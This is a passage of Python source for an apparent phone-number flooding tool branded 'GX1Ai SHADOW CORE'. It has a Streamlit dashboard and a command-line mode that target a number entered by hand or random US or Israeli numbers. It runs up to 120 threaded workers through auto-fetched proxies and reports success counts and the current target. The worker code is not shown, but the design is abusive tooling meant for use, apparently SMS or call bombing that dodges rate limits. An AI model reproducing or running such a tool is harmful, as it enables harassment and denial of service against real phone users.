    "sah",
    "sc",
    "scn",
    "sco",
    "sd",
    "se",
    "sg",
    "sgs",
    "sh",
    "shi",
    "shn",
    "si",
    "simple",
    "sk",
    "sl",
    "sli",
    "sm",
    "sn",
    "so",
    "sq",
    "sr",
    "srn",
    "ss",
    "st",
    "stq",
    "su",
    "sv",
    "sw",
    "syc",
    "szl",
    "ta",
    "te",
    "tet",
    "tg",
    "th",
    "ti",
    "tk",
    "tl",
    "tn",
    "to",
    "tpi",
    "tr",
    "ts",
    "tt",
    "tum",
    "tw",
    "ty",
    "udm",
    "ug",
    "uk",
    "ur",
    "uz",
    "ve",
    "vec",
    "vep",
    "vi",
    "vls",
    "vo",
    "wa",
    "war",
    "wo",
    "wuu",
    "xal",
    "xh",
    "xmf",
    "yi",
    "yo",
    "yue",
    "za",
    "zea",
    "zh",
    "zh-classical",
    "zh-min-nan",
    "zh-yue",
    "zu",
]


def run_streamlit_app():
  st.set_page_config(
      page_title="GX1Ai // DARK ENGINE", page_icon="🩸", layout="centered"
  )

  st.markdown(
      """
        <style>
        #MainMenu {visibility: hidden;}
        footer {visibility: hidden;}
        header {visibility: hidden;}
        [data-testid="stToolbar"] {display: none !important;}
        [data-testid="stDecoration"] {display: none !important;}
        .viewerBadge_container__r5tak {display: none !important;}
        .stAppDeployButton {display: none !important;}

        .stApp {
            background: radial-gradient(circle at top, #1f0509 0%, #09090d 55%, #040406 100%);
            color: #f3f4f6;
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
        }

        .gx-skull-banner {
            background: linear-gradient(135deg, rgba(127, 29, 29, 0.35), rgba(15, 15, 22, 0.92));
            border: 1px solid rgba(239, 68, 68, 0.55);
            box-shadow: 0 0 28px rgba(220, 38, 38, 0.25), inset 0 0 18px rgba(220, 38, 38, 0.12);
            border-radius: 16px;
            padding: 20px 18px;
            text-align: center;
            margin-bottom: 18px;
        }

        .gx-skull-title {
            font-size: 30px;
            font-weight: 900;
            letter-spacing: 3px;
            color: #ff2e4c;
            text-shadow: 0 0 14px rgba(255, 46, 76, 0.75);
            margin: 0;
        }

        .gx-skull-sub {
            font-size: 13px;
            color: #fca5a5;
            letter-spacing: 1.5px;
            margin-top: 6px;
        }

        .gx-panel {
            background: rgba(15, 16, 24, 0.88);
            border: 1px solid rgba(255, 46, 76, 0.28);
            border-radius: 14px;
            padding: 14px;
            margin-bottom: 12px;
            box-shadow: 0 8px 24px rgba(0, 0, 0, 0.55);
        }

        .gx-telemetry {
            background: linear-gradient(90deg, rgba(24, 9, 14, 0.95), rgba(12, 14, 24, 0.95));
            border-left: 4px solid #ff2e4c;
            border-right: 4px solid #e11d48;
            border-radius: 12px;
            padding: 14px;
            font-family: monospace;
            font-size: 14px;
            color: #fecdd3;
            box-shadow: 0 0 22px rgba(225, 29, 72, 0.22);
        }

        div.stButton > button {
            width: 100%;
            border-radius: 10px;
            font-weight: 800;
            letter-spacing: 1px;
            padding: 10px 14px;
            border: 1px solid rgba(255, 46, 76, 0.5);
            background: linear-gradient(135deg, #991b1b, #450a0a);
            color: #ffffff;
            transition: all 0.2s ease;
        }

        div.stButton > button:hover {
            border-color: #ff4d6d;
            box-shadow: 0 0 18px rgba(255, 46, 76, 0.55);
            transform: translateY(-1px);
        }
        </style>
        """,
      unsafe_allow_html=True,
  )

  st.markdown(
      """
        <div class="gx-skull-banner">
            <p class="gx-skull-title">☠️ GX1Ai // SHADOW CORE ☠️</p>
            <div class="gx-skull-sub">AUTO-PROXY ENGINE • ZERO FILE MODE • علــش</div>
        </div>
        """,
      unsafe_allow_html=True,
  )

  if "stop_event" not in st.session_state:
    st.session_state.stop_event = threading.Event()
  if "running" not in st.session_state:
    st.session_state.running = False

  st.markdown('<div class="gx-panel">', unsafe_allow_html=True)
  mode_label = st.selectbox(
      "🎯 Target Mode",
      [
          "1. Manual Input (Custom Number)",
          "2. USA Random Numbers (+1)",
          "3. Israel Random Numbers (+972)",
      ],
  )
  choice = mode_label.split(".")[0].strip()

  country_code, number = "", ""
  if choice == "1":
    raw_code = st.text_input("🌐 Country Code without + (e.g., 964)", value="964")
    country_code = f"+{raw_code.strip()}"
    number = st.text_input("📱 Enter Number", value="")
  elif choice == "2":
    country_code = "+1"
    number = "RANDOM"
  elif choice == "3":
    country_code = "+972"
    number = "RANDOM"

  workers_count = st.slider(
      "⚡ Turbo Threads", min_value=1, max_value=120, value=90
  )
  st.markdown("</div>", unsafe_allow_html=True)

  col1, col2 = st.columns(2)
  start_btn = col1.button("🔥 IGNITE", disabled=st.session_state.running)
  stop_btn = col2.button("🛑 TERMINATE", disabled=not st.session_state.running)

  if start_btn:
    proxies_list = load_proxies()
    with stats_lock:
      stats["ok"] = 0
      stats["error"] = 0
      stats["last_ip"] = "AUTO-POOL READY"
      stats["pool_size"] = len(proxies_list)
    st.session_state.stop_event.clear()
    st.session_state.running = True

    def launch_pool():
      with ThreadPoolExecutor(max_workers=workers_count) as executor:
        for _ in range(workers_count):
          if st.session_state.stop_event.is_set():
            break
          executor.submit(
              worker_task,
              country_code,
              number,
              proxies_list,
              foreign_langs,
              choice,
              st.session_state.stop_event,
          )
      st.session_state.running = False

    threading.Thread(target=launch_pool, daemon=True).start()

  if stop_btn:
    st.session_state.stop_event.set()
    st.session_state.running = False

  status_box = st.empty()
  while st.session_state.running:
    with stats_lock:
      ok_val = stats["ok"]
      err_val = stats["error"]
      ip_val = stats["last_ip"]
      tgt_val = stats["last_target"]
      pool_val = stats["pool_size"]
    status_box.markdown(
        f"""
            <div class="gx-telemetry">
                <div>✅ <b>Success:</b> {ok_val} &nbsp;|&nbsp; ❌ <b>Failed:</b> {err_val} &nbsp;|&nbsp; 🌐 <b>Auto-Proxies:</b> {pool_val}</div>
                <div style="margin-top:6px;">🎯 <b>Target:</b> {tgt_val} &nbsp;|&nbsp; ⚡ <b>Route:</b> {ip_val}</div>
            </div>
            """,
        unsafe_allow_html=True,
    )
    time.sleep(0.4)

  with stats_lock:
    ok_val = stats["ok"]
    err_val = stats["error"]
    ip_val = stats["last_ip"]
    tgt_val = stats["last_target"]
    pool_val = stats["pool_size"]
  status_box.markdown(
      f"""
        <div class="gx-telemetry">
            <div>✅ <b>Success:</b> {ok_val} &nbsp;|&nbsp; ❌ <b>Failed:</b> {err_val} &nbsp;|&nbsp; 🌐 <b>Auto-Proxies:</b> {pool_val}</div>
            <div style="margin-top:6px;">🎯 <b>Target:</b> {tgt_val} &nbsp;|&nbsp; ⚡ <b>Route:</b> {ip_val}</div>
        </div>
        """,
      unsafe_allow_html=True,
  )


def is_running_under_streamlit():
  try:
    from streamlit.runtime.scriptrunner import get_script_run_ctx

    return get_script_run_ctx() is not None
  except Exception:
    return False


if __name__ == "__main__":
  if is_running_under_streamlit():
    run_streamlit_app()
  else:
    os.system("cls" if os.name == "nt" else "clear")
    ascii_art = pyfiglet.figlet_format("GX1Ai", font="slant")
    print(colored(ascii_art, "red", attrs=["bold"]))

    print(colored("☠️ SHADOW ENGINE // AUTO-PROXY MODE", "red", attrs=["bold"]))
    print("1. Manual Input (Custom Number)")
    print("2. USA Random Numbers (+1)")
    print("3. Israel Random Numbers (+972)")

    choice = input(colored("\nSelect Mode: ", "white"))

    country_code, number = "", ""
    if choice == "1":
      country_code = get_country_code()
      number = input(colored("📱 Enter Number: ", "green"))
    elif choice == "2":
      country_code = "+1"
      number = "RANDOM"
    elif choice == "3":
      country_code = "+972"
      number = "RANDOM"
    else:
      sys.exit()

    proxies_list = load_proxies()
    print(
        colored(
            f"\n[*] AUTO-FETCHED {len(proxies_list)} PROXIES. INITIALIZING...",
            "yellow",
        )
    )
    cli_stop_event = threading.Event()

    with ThreadPoolExecutor(max_workers=100) as executor:
      for _ in range(100):
        executor.submit(
            worker_task,
            country_code,
            number,
            proxies_list,
            foreign_langs,
            choice,
            cli_stop_event,
        )
